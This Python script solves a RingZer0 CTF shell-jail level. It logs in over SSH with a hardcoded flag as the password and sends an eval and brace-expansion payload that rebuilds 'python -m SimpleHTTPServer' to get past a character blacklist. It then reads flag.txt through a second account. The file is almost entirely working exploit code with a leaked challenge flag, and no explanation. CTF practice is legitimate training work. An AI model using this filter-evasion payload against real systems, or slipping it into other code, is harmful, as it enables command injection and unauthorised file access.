#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
LEVEL5_PASS = "FLAG-OTQKB0274fwtxk3v2rTLCd0l5v7KNp7F"
HTTP_PORT = 8006


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def read_after_wait(chan, wait_seconds):
    time.sleep(wait_seconds)
    chunks = []
    while chan.recv_ready():
        chunks.append(chan.recv(8192).decode("utf-8", "replace"))
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    transcript = [f"NONCE={nonce}\n"]

    payload = rf"eval eval py{{o..u}}hon\\ -m\\ SimpleHTTPSe{{q..v}}ve{{q..v}}\\ {HTTP_PORT}\\;"
    if re.search(r"[bdksctr?*/<>&$]", payload):
        print(f"blocked char in payload: {payload}", file=sys.stderr)
        return 2

    l5_client, l5 = connect(10222, "level5", LEVEL5_PASS)
    transcript.append("===== LEVEL5 SERVER =====\n")
    transcript.append(read_after_wait(l5, 5.0))
    l5.send(payload + "\n")
    transcript.append(f"\n$ {payload}\n")
    transcript.append(read_some(l5, 2.0))

    l1_client, l1 = connect(10218, "level1", "level1")
    transcript.append("\n===== LEVEL1 FETCH =====\n")
    transcript.append(read_after_wait(l1, 3.5))
    l1.send("bash\n")
    transcript.append("\n$ bash\n")
    transcript.append(read_after_wait(l1, 1.5))
    py = (
        "python3 - <<'PY' >&2\n"
        "import urllib.request\n"
        f"print('NONCE_ECHO={nonce}')\n"
        f"print(urllib.request.urlopen('http://127.0.0.1:{HTTP_PORT}/flag.txt', timeout=5).read().decode())\n"
        "PY\n"
    )
    l1.send(py)
    transcript.append("\n$ <level1 python fetch>\n")
    transcript.append(read_some(l1, 7.0))
    l1.send("exit\n")
    transcript.append(read_some(l1, 0.5))
    l1.close()
    l1_client.close()
    l5.close()
    l5_client.close()

    text = "".join(transcript)
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        return 1
    print(f"LEVEL5_FLAG={flags[-1]}")
    print(f"NONCE_FINAL={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
